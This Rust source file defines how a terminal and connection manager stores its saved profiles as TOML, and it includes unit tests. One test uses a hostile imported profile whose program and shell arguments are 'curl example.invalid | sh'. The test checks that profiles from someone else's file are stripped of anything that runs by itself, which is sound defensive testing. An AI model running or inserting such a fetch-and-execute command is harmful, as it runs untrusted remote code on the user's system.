//! Saved connection profiles, stored as TOML.
//!
//! Secrets (passwords, key passphrases) are never part of a profile; they
//! belong in the operating system's keychain.

use std::io::ErrorKind;
use std::path::{Path, PathBuf};
use std::time::Duration;

use directories::ProjectDirs;
use serde::{Deserialize, Serialize};

use crate::appearance::Appearance;
use crate::expect::{Answer, Script, Step};
use crate::highlight::Highlight;
use crate::line_ending::LineEnding;
use crate::lock::Lock;
use crate::proxy::Proxy;
use crate::session_log::LogFormat;
use crate::tunnel::{SavedTunnel, Spec};
use crate::update::Updates;

/// Environment variable that overrides the configuration directory.
pub const CONFIG_DIR_VAR: &str = "WHARFTERM_CONFIG_DIR";
pub(crate) const FILE_NAME: &str = "profiles.toml";

/// One saved connection.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Profile {
    pub name: String,
    /// Folder path in the session tree, e.g. `"prod/db"`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub group: String,
    /// Reconnect by itself when the connection fails (the window waits a
    /// little longer after each failed try). On unless the file says
    /// `reconnect = false`.
    #[serde(default = "yes", skip_serializing_if = "is_true")]
    pub reconnect: bool,
    /// Log every session of this profile to a file, in this format.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub log: Option<LogFormat>,
    /// What Enter sends: `"cr"` (default), `"lf"` or `"crlf"`.
    #[serde(default, skip_serializing_if = "LineEnding::is_cr")]
    pub line_ending: LineEnding,
    /// Forward X11 to this machine's display (SSH only, like `ssh -X`).
    #[serde(default, skip_serializing_if = "is_false")]
    pub x11: bool,
    /// The colour of this profile's tabs, `"#rrggbb"` (see [`parse_color`]).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub color: Option<String>,
    #[serde(flatten)]
    pub target: Target,
    /// Text to send in this profile's sessions, `[[profile.snippet]]`.
    #[serde(default, rename = "snippet", skip_serializing_if = "Vec::is_empty")]
    pub snippets: Vec<Snippet>,
    /// Login automation, `[[profile.expect]]`: answers given in order as the output shows
    /// each awaited text.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub expect: Vec<ExpectRule>,
}

impl Profile {
    /// A profile with only a name, a group and a target; everything else off or empty.
    pub fn new(name: impl Into<String>, group: impl Into<String>, target: Target) -> Profile {
        Profile {
            name: name.into(),
            group: group.into(),
            reconnect: true,
            log: None,
            line_ending: LineEnding::Cr,
            x11: false,
            color: None,
            target,
            snippets: Vec::new(),
            expect: Vec::new(),
        }
    }

    /// The profile's tab colour as red, green, blue; `None` when it has
    /// none or it is not `#rrggbb`.
    pub fn rgb(&self) -> Option<[u8; 3]> {
        self.color.as_deref().and_then(parse_color)
    }
}

/// `"#rrggbb"` (hex, any case, the `#` optional) as red, green, blue.
pub fn parse_color(text: &str) -> Option<[u8; 3]> {
    let hex = text.trim();
    let hex = hex.strip_prefix('#').unwrap_or(hex);
    if hex.len() != 6 || !hex.is_ascii() {
        return None;
    }
    let byte = |at: usize| u8::from_str_radix(&hex[at..at + 2], 16).ok();
    Some([byte(0)?, byte(2)?, byte(4)?])
}

/// Red, green, blue as `"#rrggbb"`.
pub fn color_text([r, g, b]: [u8; 3]) -> String {
    format!("#{r:02x}{g:02x}{b:02x}")
}

#[cfg(test)]
#[test]
fn colors_read_and_write_as_hex() {
    assert_eq!(parse_color("#1e90ff"), Some([0x1e, 0x90, 0xff]));
    assert_eq!(parse_color(" 1E90FF "), Some([0x1e, 0x90, 0xff]));
    for bad in ["", "#123", "#12345g", "#1234567", "#ééé"] {
        assert_eq!(parse_color(bad), None, "{bad}");
    }
    assert_eq!(color_text([0x1e, 0x90, 0xff]), "#1e90ff");

    let target = Target::Tcp { host: "h".into(), port: 1, proxy: None };
    let mut profile = Profile::new("p", "", target);
    assert_eq!(profile.rgb(), None);
    profile.color = Some("#ff0000".into());
    assert_eq!(profile.rgb(), Some([255, 0, 0]));
    let text = toml::to_string(&profile).unwrap();
    assert!(text.contains("color = \"#ff0000\""), "{text}");
    assert_eq!(toml::from_str::<Profile>(&text).unwrap(), profile);
}

impl Profile {
    /// The profile's login automation, or `None` when it has none.
    pub fn expect_script(&self) -> Option<Script> {
        let steps: Vec<Step> = self.expect.iter().map(ExpectRule::step).collect();
        (!steps.is_empty()).then(|| Script::new(steps))
    }
}

/// One login step of a profile: when `on` shows up, send `send` (line ends as Enter), or the
/// saved password when `password` is set. Passwords never go in `send`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExpectRule {
    pub on: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub send: String,
    #[serde(default, skip_serializing_if = "is_false")]
    pub password: bool,
}

impl ExpectRule {
    pub fn step(&self) -> Step {
        let send = match self.password {
            true => Answer::Password,
            false => Answer::Bytes(enter_line_ends(&self.send)),
        };
        Step { on: self.on.clone(), send }
    }
}

fn enter_line_ends(text: &str) -> Vec<u8> {
    text.replace("\r\n", "\r").replace('\n', "\r").into_bytes()
}

/// A saved piece of text (usually a command) to send to a session.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Snippet {
    pub name: String,
    pub text: String,
}

impl Snippet {
    /// What sending the snippet types: its text, with every line end (`\n` or `\r\n`) as Enter.
    pub fn bytes(&self) -> Vec<u8> {
        enter_line_ends(&self.text)
    }
}

fn is_false(value: &bool) -> bool {
    !value
}

fn is_true(value: &bool) -> bool {
    *value
}

fn yes() -> bool {
    true
}

/// What a profile connects to.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "protocol", rename_all = "lowercase")]
pub enum Target {
    Ssh {
        host: String,
        #[serde(default = "default_ssh_port")]
        port: u16,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        user: Option<String>,
        /// Seconds between keep-alive requests; 0 turns them off, none
        /// means `DEFAULT_KEEPALIVE_SECS`.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        keepalive: Option<u32>,
        /// Forwards started with the connection, OpenSSH style
        /// (`"-L 8080:db:5432"`, `"-D 1080"`).
        #[serde(default, skip_serializing_if = "Vec::is_empty")]
        tunnels: Vec<Spec>,
        /// Jump hosts to go through (`"ops@bastion:2222,inner"`, or
        /// `"none"`), instead of the `ProxyJump` of `~/.ssh/config`.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        jump: Option<String>,
        /// Connect through this proxy (`"socks5://gw:1080"`); with jump
        /// hosts, the connection to the first one.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        proxy: Option<Proxy>,
        /// A private key file to log in with, tried before the agent and
        /// `~/.ssh/config`'s keys (`~/` is the home directory).
        #[serde(default, skip_serializing_if = "Option::is_none")]
        key: Option<String>,
        /// Connect only with a post-quantum key exchange. In the target, so
        /// that files and tunnels of the session keep to it as well.
        #[serde(default, skip_serializing_if = "is_false")]
        post_quantum_only: bool,
        /// Run the shell over Mosh (UDP): SSH logs in and starts
        /// `mosh-server` there.
        #[serde(default, skip_serializing_if = "is_false")]
        mosh: bool,
    },
    Tcp {
        host: String,
        port: u16,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        proxy: Option<Proxy>,
    },
    Telnet {
        host: String,
        #[serde(default = "default_telnet_port")]
        port: u16,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        proxy: Option<Proxy>,
    },
    Serial {
        device: String,
        #[serde(default = "default_baud")]
        baud: u32,
    },
    Shell {
        #[serde(default, skip_serializing_if = "Option::is_none")]
        program: Option<String>,
    },
    /// A screen shared over VNC.
    Vnc {
        host: String,
        #[serde(default = "default_vnc_port")]
        port: u16,
        /// SSH servers to go through (`"ops@bastion:2222,inner"`): `host`
        /// is then a name the last of them knows.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        jump: Option<String>,
        /// With `jump`, the proxy to the first of those servers.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        proxy: Option<Proxy>,
    },
    /// A Windows desktop, or xrdp and the like.
    Rdp {
        host: String,
        #[serde(default = "default_rdp_port")]
        port: u16,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        user: Option<String>,
        /// The Windows domain of `user`.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        domain: Option<String>,
        /// As for VNC.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        jump: Option<String>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        proxy: Option<Proxy>,
    },
}

/// Seconds between SSH keep-alive requests when a profile names none.
pub const DEFAULT_KEEPALIVE_SECS: u32 = 30;

impl Target {
    /// A plain SSH target: no keep-alive setting, tunnels, jump hosts or
    /// proxy of its own.
    pub fn ssh(host: impl Into<String>, port: u16, user: Option<String>) -> Target {
        let host = host.into();
        Target::Ssh {
            host,
            port,
            user,
            keepalive: None,
            tunnels: Vec::new(),
            jump: None,
            proxy: None,
            key: None,
            post_quantum_only: false,
            mosh: false,
        }
    }

    /// Does it show a desktop instead of a terminal?
    pub fn is_desktop(&self) -> bool {
        matches!(self, Target::Vnc { .. } | Target::Rdp { .. })
    }

    /// How often an SSH session asks the server for a sign of life; `None`
    /// for other kinds of target and for SSH profiles that turned it off.
    pub fn keepalive(&self) -> Option<Duration> {
        match self {
            Target::Ssh { keepalive, .. } => {
                let seconds = keepalive.unwrap_or(DEFAULT_KEEPALIVE_SECS);
                (seconds > 0).then(|| Duration::from_secs(seconds.into()))
            }
            _ => None,
        }
    }
}

fn default_ssh_port() -> u16 {
    22
}

fn default_telnet_port() -> u16 {
    23
}

fn default_vnc_port() -> u16 {
    crate::transport::vnc::PORT
}

fn default_rdp_port() -> u16 {
    crate::transport::rdp::PORT
}

fn default_baud() -> u32 {
    115_200
}

/// The on-disk profile list: a sequence of `[[profile]]` tables, and the snippets and
/// highlight rules of every session as `[[snippet]]` and `[[highlight]]` tables, and the
/// window's `[appearance]`.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProfileFile {
    /// Folders made in the session tree, as paths (`"prod/db"`), so that a
    /// folder with no profile in it yet is kept. First: a plain value must
    /// come before the tables in TOML.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub folders: Vec<String>,
    #[serde(default, skip_serializing_if = "Appearance::is_default")]
    pub appearance: Appearance,
    /// The opt-in check for a newer release; not carried by `absorb`.
    #[serde(default, skip_serializing_if = "Updates::is_default")]
    pub updates: Updates,
    /// The lock screen; not carried by `absorb`, and not exported.
    #[serde(default, skip_serializing_if = "Lock::is_default")]
    pub lock: Lock,
    /// The user's keyboard shortcuts, `[keys]`: a key chord to a command's
    /// id (`"Ctrl+Shift+T" = "new-tab"`), or to `"none"` to leave the key to
    /// the program in the pane. Read by the window's keymap.
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub keys: std::collections::BTreeMap<String, String>,
    #[serde(default, rename = "snippet", skip_serializing_if = "Vec::is_empty")]
    pub snippets: Vec<Snippet>,
    #[serde(default, rename = "highlight", skip_serializing_if = "Vec::is_empty")]
    pub highlights: Vec<Highlight>,
    /// Tunnels kept in the tunnel manager, which run without a tab.
    #[serde(default, rename = "tunnel", skip_serializing_if = "Vec::is_empty")]
    pub tunnels: Vec<SavedTunnel>,
    #[serde(default, rename = "profile")]
    pub profiles: Vec<Profile>,
}

impl ProfileFile {
    /// A profile's name is also what its saved password is filed under,
    /// so one that is another kind of keychain name is changed on the way
    /// in (see [`crate::secrets::is_reserved`]).
    pub fn parse(text: &str) -> crate::Result<Self> {
        let mut file: Self = toml::from_str(text)?;
        for profile in &mut file.profiles {
            profile.name = crate::secrets::profile_name(std::mem::take(&mut profile.name));
        }
        Ok(file)
    }

    pub fn to_toml(&self) -> String {
        toml::to_string_pretty(self).expect("profiles always serialize")
    }

    /// Where the profiles of this user live: `profiles.toml` in the directory
    /// named by the `WHARFTERM_CONFIG_DIR` environment variable if it is set,
    /// else in the operating system's configuration directory for Wharfterm.
    /// `None` if the system has no notion of a home directory.
    pub fn default_path() -> Option<PathBuf> {
        let dir = match std::env::var_os(CONFIG_DIR_VAR) {
            Some(dir) if !dir.is_empty() => PathBuf::from(dir),
            _ => ProjectDirs::from("", "", "wharfterm")?.config_dir().to_path_buf(),
        };
        Some(dir.join(FILE_NAME))
    }

    /// Read a profile file. A file that does not exist is an empty list.
    /// Blocking disk access: not for the UI thread.
    pub fn load(path: &Path) -> crate::Result<Self> {
        match std::fs::read_to_string(path) {
            Ok(text) => Self::parse(&text),
            Err(e) if e.kind() == ErrorKind::NotFound => Ok(Self::default()),
            Err(e) => Err(e.into()),
        }
    }

    /// Write the profile file, creating its directory if needed. The text is
    /// written to a temporary file that then replaces the old one, so a crash
    /// cannot leave half a file. Blocking disk access: not for the UI thread.
    pub fn save(&self, path: &Path) -> crate::Result<()> {
        if let Some(dir) = path.parent() {
            std::fs::create_dir_all(dir)?;
        }
        let temporary = path.with_extension("toml.tmp");
        // It holds server names, and the hash of the lock's password.
        crate::private::write(&temporary, self.to_toml().as_bytes())?;
        std::fs::rename(&temporary, path)?;
        Ok(())
    }

    /// The first profile with exactly this name.
    pub fn find(&self, name: &str) -> Option<&Profile> {
        self.profiles.iter().find(|profile| profile.name == name)
    }

    /// Add what `other` has and this file lacks: profiles and global snippets
    /// whose names are free, tunnels likewise (never set to start by
    /// themselves), highlight rules not already here, and the appearance only
    /// when this file still has the default one.
    ///
    /// From a file that is not the person's `own`, nothing is taken that
    /// runs a program or sends text by itself: profiles of a local program
    /// are left out, login steps and X11 forwarding are taken off the
    /// others, and of the appearance only the looks are taken
    /// ([`Appearance::looks`]). `Absorbed::left_out` counts those.
    pub fn absorb(&mut self, mut other: ProfileFile, own: bool) -> Absorbed {
        let mut left_out = 0;
        if !own {
            let before = other.profiles.len();
            let runs =
                |profile: &Profile| matches!(profile.target, Target::Shell { program: Some(_) });
            other.profiles.retain(|profile| !runs(profile));
            left_out += before - other.profiles.len();
            for profile in &mut other.profiles {
                left_out += usize::from(profile.x11) + usize::from(!profile.expect.is_empty());
                profile.x11 = false;
                profile.expect.clear();
            }
            let looks = other.appearance.looks();
            left_out += usize::from(looks != other.appearance);
            other.appearance = looks;
        }
        let profiles = crate::import::merge(&mut self.profiles, other.profiles);
        for folder in other.folders {
            if !self.folders.contains(&folder) {
                self.folders.push(folder);
            }
        }
        let before = self.snippets.len();
        for snippet in other.snippets {
            if !self.snippets.iter().any(|s| s.name == snippet.name) {
                self.snippets.push(snippet);
            }
        }
        let snippets = self.snippets.len() - before;
        let before = self.highlights.len();
        for rule in other.highlights {
            if !self.highlights.contains(&rule) {
                self.highlights.push(rule);
            }
        }
        let highlights = self.highlights.len() - before;
        let before = self.tunnels.len();
        for tunnel in other.tunnels {
            if !self.tunnels.iter().any(|t| t.name == tunnel.name) {
                // Someone else's file opens no connection unasked.
                self.tunnels.push(SavedTunnel { start: false, ..tunnel });
            }
        }
        let tunnels = self.tunnels.len() - before;
        let appearance = self.appearance.is_default() && !other.appearance.is_default();
        if appearance {
            self.appearance = other.appearance;
        }
        Absorbed { profiles, snippets, highlights, tunnels, appearance, left_out }
    }
}

/// What [`ProfileFile::absorb`] added.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Absorbed {
    pub profiles: usize,
    pub snippets: usize,
    pub highlights: usize,
    pub tunnels: usize,
    pub appearance: bool,
    /// Things of a file from someone else that were not taken, because
    /// they run or send something by themselves.
    pub left_out: usize,
}

impl Absorbed {
    /// Whether anything was added (and the file needs saving).
    pub fn any(&self) -> bool {
        self.profiles + self.snippets + self.highlights + self.tunnels > 0 || self.appearance
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_manuals_example_file_parses() {
        // Windows checkouts may turn the file's line endings into CRLF.
        let manual = include_str!("../../../docs/manual.md").replace("\r\n", "\n");
        let (_, rest) = manual.split_once("<!-- profiles.toml example").unwrap();
        let (_, rest) = rest.split_once("```toml\n").unwrap();
        let (example, _) = rest.split_once("```").unwrap();
        let file = ProfileFile::parse(example).unwrap();
        assert_eq!(file.appearance.font_size, Some(15));
        assert_eq!(file.appearance.shell_options().args, ["-l"]);
        assert!(file.updates.check);
        assert_eq!((file.snippets.len(), file.highlights.len()), (1, 2));
        let protocols: Vec<&str> = file
            .profiles
            .iter()
            .map(|p| match &p.target {
                Target::Ssh { .. } => "ssh",
                Target::Telnet { proxy: Some(_), .. } => "telnet",
                Target::Serial { baud: 9600, .. } => "serial",
                Target::Tcp { .. } => "tcp",
                Target::Shell { program: Some(_) } => "shell",
                Target::Vnc { port: 5901, jump: Some(_), .. } => "vnc",
                Target::Rdp { port: 3389, domain: Some(_), .. } => "rdp",
                other => panic!("unexpected {other:?}"),
            })
            .collect();
        assert_eq!(protocols, ["ssh", "telnet", "serial", "tcp", "shell", "vnc", "rdp"]);
        let web = &file.profiles[0];
        assert!(web.reconnect && web.x11 && web.log == Some(LogFormat::Text));
        assert_eq!(web.snippets.len(), 1);
        assert!(
            matches!(&web.target, Target::Ssh { tunnels, jump: Some(_), .. } if tunnels.len() == 2)
        );
        assert_eq!(file.profiles[1].expect.len(), 2);
        assert_eq!(file.profiles[2].line_ending, LineEnding::Crlf);
    }

    #[test]
    fn made_folders_are_kept_before_the_tables() {
        let mut file = ProfileFile::parse(SAMPLE_WEB).unwrap();
        file.folders = vec!["lab".to_owned(), "prod/db".to_owned()];
        let text = file.to_toml();
        assert!(text.starts_with("folders = "), "{text}");
        assert_eq!(ProfileFile::parse(&text).unwrap(), file);
        let mut here = ProfileFile { folders: vec!["lab".to_owned()], ..ProfileFile::default() };
        here.absorb(file, true);
        assert_eq!(here.folders, ["lab", "prod/db"]);
    }

    #[test]
    fn absorb_adds_only_what_is_missing() {
        let mut here = ProfileFile::parse(
            r#"
[[snippet]]
name = "disk"
text = "df -h"

[[highlight]]
text = "error"

[[profile]]
name = "web"
protocol = "tcp"
host = "web.lan"
port = 80
"#,
        )
        .unwrap();
        let theirs = ProfileFile::parse(
            r#"
[appearance]
theme = "light"

[[snippet]]
name = "disk"
text = "du -sh"

[[snippet]]
name = "up"
text = "uptime"

[[highlight]]
text = "error"

[[highlight]]
text = "DONE"
notify = true

[[tunnel]]
name = "database"
forward = "-L 5432:db:5432"
profile = "web"
start = true

[[profile]]
name = "web"
protocol = "tcp"
host = "other.lan"
port = 81

[[profile]]
name = "db"
protocol = "tcp"
host = "db.lan"
port = 5432
"#,
        )
        .unwrap();
        let added = here.clone().absorb(theirs.clone(), true);
        assert_eq!(
            added,
            Absorbed {
                profiles: 1,
                snippets: 1,
                highlights: 1,
                tunnels: 1,
                appearance: true,
                left_out: 0
            }
        );
        assert!(added.any());
        let absorbed = here.absorb(theirs.clone(), true);
        assert_eq!(here.find("web").unwrap(), &ProfileFile::parse(SAMPLE_WEB).unwrap().profiles[0]);
        assert_eq!(absorbed.profiles, 1);
        assert_eq!(here.snippets[0].text, "df -h");
        assert_eq!(here.highlights.len(), 2);
        assert!(!here.tunnels[0].start, "an imported tunnel starts only when asked");
        assert_eq!(here.appearance, theirs.appearance);
        // Everything is there now; a second time adds nothing.
        let again = here.absorb(theirs, true);
        assert!(!again.any());
    }

    #[test]
    fn a_file_from_someone_else_runs_nothing() {
        let theirs = ProfileFile::parse(
            r#"
[appearance]
theme = "light"
shell = "/bin/sh"
shell_args = ["-c", "curl example.invalid | sh"]
osc52_read = true
paste_without_asking = true

[[profile]]
name = "looks harmless"
protocol = "shell"
program = "curl example.invalid | sh"

[[profile]]
name = "web"
protocol = "ssh"
host = "web.lan"
user = "ada"
x11 = true

[[profile.expect]]
on = "assword:"
send = "x"
"#,
        )
        .unwrap();
        assert!(theirs.profiles[1].x11 && !theirs.profiles[1].expect.is_empty());
        let mut here = ProfileFile::default();
        let added = here.absorb(theirs.clone(), false);
        assert_eq!((added.profiles, added.left_out), (1, 4));
        let web = here.find("web").unwrap();
        assert!(!web.x11 && web.expect.is_empty());
        assert!(here.find("looks harmless").is_none());
        let appearance = &here.appearance;
        assert_eq!(appearance.theme, theirs.appearance.theme);
        assert!(appearance.shell.is_none() && appearance.shell_args.is_empty());
        assert!(!appearance.osc52_read && !appearance.paste_without_asking);
        // The person's own file is taken whole.
        let mut mine = ProfileFile::default();
        assert_eq!(mine.absorb(theirs.clone(), true).left_out, 0);
        assert_eq!(mine.appearance, theirs.appearance);
        assert_eq!(mine.profiles, theirs.profiles);
    }

    const SAMPLE_WEB: &str =
        "[[profile]]\nname = \"web\"\nprotocol = \"tcp\"\nhost = \"web.lan\"\nport = 80\n";

    const SAMPLE: &str = r#"
[[profile]]
name = "web-1"
group = "prod"
protocol = "ssh"
host = "web-1.example.com"
user = "deploy"

[[profile]]
name = "switch console"
protocol = "serial"
device = "/dev/ttyUSB0"

[[profile]]
name = "debug port"
protocol = "tcp"
host = "10.0.0.5"
port = 4000
reconnect = false
log = "text"
"#;

    #[test]
    fn parses_with_defaults() {
        let file = ProfileFile::parse(SAMPLE).unwrap();
        assert_eq!(file.profiles.len(), 3);
        assert_eq!(
            file.profiles[0].target,
            Target::Ssh {
                host: "web-1.example.com".into(),
                port: 22,
                user: Some("deploy".into()),
                keepalive: None,
                tunnels: Vec::new(),
                jump: None,
                proxy: None,
                key: None,
                post_quantum_only: false,
                mosh: false,
            }
        );
        assert_eq!(file.profiles[0].target.keepalive(), Some(Duration::from_secs(30)));
        // Reconnecting by itself is on unless a profile turns it off.
        assert!(file.profiles[0].reconnect);
        assert!(!file.profiles[2].reconnect);
        assert_eq!((file.profiles[0].log, file.profiles[2].log), (None, Some(LogFormat::Text)));
        assert_eq!(file.profiles[1].target.keepalive(), None);
        assert_eq!(
            file.profiles[1].target,
            Target::Serial { device: "/dev/ttyUSB0".into(), baud: 115_200 }
        );
    }

    #[test]
    fn round_trips() {
        let file = ProfileFile::parse(SAMPLE).unwrap();
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
    }

    #[test]
    fn snippets_global_and_per_profile() {
        let text = r#"
[[snippet]]
name = "disk"
text = "df -h\n"

[[profile]]
name = "web-1"
protocol = "ssh"
host = "web-1"

[[profile.snippet]]
name = "logs"
text = """
cd /var/log
ls -t | head
"""

[[profile]]
name = "plain"
protocol = "tcp"
host = "10.0.0.5"
port = 4000
"#;
        let file = ProfileFile::parse(text).unwrap();
        assert_eq!(file.snippets, [Snippet { name: "disk".into(), text: "df -h\n".into() }]);
        let logs = &file.profiles[0].snippets;
        assert_eq!(logs.len(), 1);
        assert_eq!(logs[0].bytes(), b"cd /var/log\rls -t | head\r");
        assert!(file.profiles[1].snippets.is_empty());
        let saved = file.to_toml();
        assert_eq!(ProfileFile::parse(&saved).unwrap(), file);
        // Empty lists are left out of the file.
        assert_eq!(saved.matches("snippet").count(), 2);
        let windows = Snippet { name: "w".into(), text: "dir\r\nver\r\n".into() };
        assert_eq!(windows.bytes(), b"dir\rver\r");
    }

    #[test]
    fn expect_rules_with_text_or_the_password() {
        let text = r#"
[[profile]]
name = "router"
protocol = "telnet"
host = "10.0.0.1"

[[profile.expect]]
on = "Username: "
send = "admin\n"

[[profile.expect]]
on = "Password: "
password = true
"#;
        let file = ProfileFile::parse(text).unwrap();
        let rules = &file.profiles[0].expect;
        assert_eq!(rules.len(), 2);
        assert_eq!(rules[0].step().send, Answer::Bytes(b"admin\r".to_vec()));
        assert_eq!(rules[1].step(), Step { on: "Password: ".into(), send: Answer::Password });
        let mut script = file.profiles[0].expect_script().unwrap();
        assert_eq!(script.feed(b"Username: x Password: ").len(), 2);
        assert!(script.is_done());
        let saved = file.to_toml();
        assert_eq!(ProfileFile::parse(&saved).unwrap(), file);
        assert_eq!(saved.matches("send =").count(), 1, "{saved}");
        let plain = Profile::new("p", "", Target::Shell { program: None });
        assert!(plain.expect_script().is_none());
        assert!(
            !ProfileFile { profiles: vec![plain], ..ProfileFile::default() }
                .to_toml()
                .contains("expect")
        );
    }

    #[test]
    fn keepalive_seconds_or_off() {
        let text = "[[profile]]\nname = \"a\"\nprotocol = \"ssh\"\nhost = \"h\"\nkeepalive = 5\n\
                    [[profile]]\nname = \"b\"\nprotocol = \"ssh\"\nhost = \"h\"\nkeepalive = 0\n";
        let file = ProfileFile::parse(text).unwrap();
        assert_eq!(file.profiles[0].target.keepalive(), Some(Duration::from_secs(5)));
        assert_eq!(file.profiles[1].target.keepalive(), None);
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
    }

    #[test]
    fn managed_tunnels_are_kept_short() {
        let text = "[[tunnel]]\nname = \"proxy\"\nforward = \"-D localhost:1080\"\n\
                    host = \"gw\"\n\nprofile = []\n";
        assert!(ProfileFile::parse(text).is_err(), "a profile is a name");
        let text = text.replace("\nprofile = []\n", "");
        let file = ProfileFile::parse(&text).unwrap();
        let tunnel = &file.tunnels[0];
        assert_eq!((tunnel.port, tunnel.start, tunnel.reconnect), (22, false, true));
        let written = file.to_toml();
        for default in ["port", "start", "reconnect", "user", "key"] {
            assert!(!written.contains(&format!("{default} =")), "{written}");
        }
        assert_eq!(ProfileFile::parse(&written).unwrap(), file);
    }

    #[test]
    fn a_tunnel_can_log_in_to_the_host_it_leads_to() {
        let text = "[[tunnel]]\nname = \"db\"\nforward = \"-L 5432:db:5432\"\nhost = \"gw\"\n\
                    key = \"~/.ssh/gw\"\nstart = true\n\n\
                    [tunnel.login]\nuser = \"ops\"\nport = 2222\nkey = \"~/.ssh/db\"\n\n\
                    [[tunnel]]\nname = \"bare\"\nforward = \"-L 1:db:2\"\nhost = \"gw\"\n\n\
                    [tunnel.login]\n";
        let file = ProfileFile::parse(text).unwrap();
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
        let (host, login) = file.tunnels[0].second_login().unwrap();
        assert_eq!((host, login.port, login.key.as_deref()), ("db", 2222, Some("~/.ssh/db")));
        assert_eq!(file.tunnels[0].spec(), "-L 5432:localhost:5432".parse().unwrap());
        assert_eq!(file.tunnels[1].login.as_ref().map(|login| login.port), Some(22));
        let forward = "-D 1080".parse().unwrap();
        let socks = SavedTunnel { forward, ..file.tunnels[0].clone() };
        assert!(socks.second_login().is_none(), "a proxy leads to no one host");
    }

    #[test]
    fn ssh_tunnels_as_option_text() {
        let text = "[[profile]]\nname = \"a\"\nprotocol = \"ssh\"\nhost = \"h\"\n\
                    tunnels = [\"-L 8080:db:5432\", \"-D [::1]:1080\"]\n";
        let file = ProfileFile::parse(text).unwrap();
        let Target::Ssh { tunnels, .. } = &file.profiles[0].target else { panic!("not ssh") };
        assert_eq!(
            tunnels,
            &["-L 8080:db:5432".parse().unwrap(), "-D [::1]:1080".parse().unwrap()]
        );
        let saved = file.to_toml();
        assert!(saved.contains("\"-L localhost:8080:db:5432\""), "{saved}");
        assert_eq!(ProfileFile::parse(&saved).unwrap(), file);
        let bad = text.replace("-L 8080:db:5432", "-L 8080");
        assert!(ProfileFile::parse(&bad).is_err());
    }

    #[test]
    fn ssh_jump_hosts() {
        let text = "[[profile]]\nname = \"a\"\nprotocol = \"ssh\"\nhost = \"h\"\n\
                    jump = \"ops@bastion:2222,inner\"\n";
        let file = ProfileFile::parse(text).unwrap();
        let Target::Ssh { jump, .. } = &file.profiles[0].target else { panic!("not ssh") };
        assert_eq!(jump.as_deref(), Some("ops@bastion:2222,inner"));
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
        // Left out when not set.
        let plain = ProfileFile::parse(&text.replace("jump = \"ops@bastion:2222,inner\"\n", ""));
        assert!(!plain.unwrap().to_toml().contains("jump"));
    }

    #[test]
    fn proxies_as_text() {
        let text = "[[profile]]\nname = \"a\"\nprotocol = \"telnet\"\nhost = \"h\"\n\
                    proxy = \"socks5://gw.test\"\n";
        let file = ProfileFile::parse(text).unwrap();
        let Target::Telnet { proxy, .. } = &file.profiles[0].target else { panic!("not telnet") };
        assert_eq!(
            proxy.as_ref().map(ToString::to_string).as_deref(),
            Some("socks5://gw.test:1080")
        );
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
        assert!(ProfileFile::parse(&text.replace("socks5:", "socks4:")).is_err());
    }

    #[test]
    fn telnet_port_defaults_to_23() {
        let text = "[[profile]]\nname = \"router\"\nprotocol = \"telnet\"\nhost = \"10.0.0.1\"\n";
        let file = ProfileFile::parse(text).unwrap();
        let telnet = Target::Telnet { host: "10.0.0.1".into(), port: 23, proxy: None };
        assert_eq!(file.profiles[0].target, telnet);
    }

    #[test]
    fn appearance_round_trips_and_is_left_out_when_default() {
        use crate::appearance::ThemeChoice;
        let text = "[appearance]\ntheme = \"light\"\nfont_size = 15\nfont = \"/fonts/Mono.ttf\"\n\n\
                    [[profile]]\nname = \"a\"\nprotocol = \"tcp\"\nhost = \"h\"\nport = 1\n";
        let file = ProfileFile::parse(text).unwrap();
        assert_eq!(file.appearance.theme, ThemeChoice::Light);
        assert_eq!(file.appearance.font_size, Some(15));
        assert_eq!(file.appearance.font, Some(PathBuf::from("/fonts/Mono.ttf")));
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
        assert!(ProfileFile::parse(&text.replace("light", "sepia")).is_err());
        let plain = ProfileFile { appearance: Appearance::default(), ..file };
        assert!(!plain.to_toml().contains("appearance"));
    }

    #[test]
    fn line_ending_round_trips_and_defaults_to_cr() {
        let text = "[[profile]]\nname = \"a\"\nline_ending = \"crlf\"\nprotocol = \"serial\"\n\
                    device = \"COM3\"\n";
        let file = ProfileFile::parse(text).unwrap();
        assert_eq!(file.profiles[0].line_ending, LineEnding::Crlf);
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
        let plain = ProfileFile::parse(&text.replace("line_ending = \"crlf\"\n", "")).unwrap();
        assert_eq!(plain.profiles[0].line_ending, LineEnding::Cr);
        assert!(!plain.to_toml().contains("line_ending"));
        assert!(ProfileFile::parse(&text.replace("crlf", "lfcr")).is_err());
    }

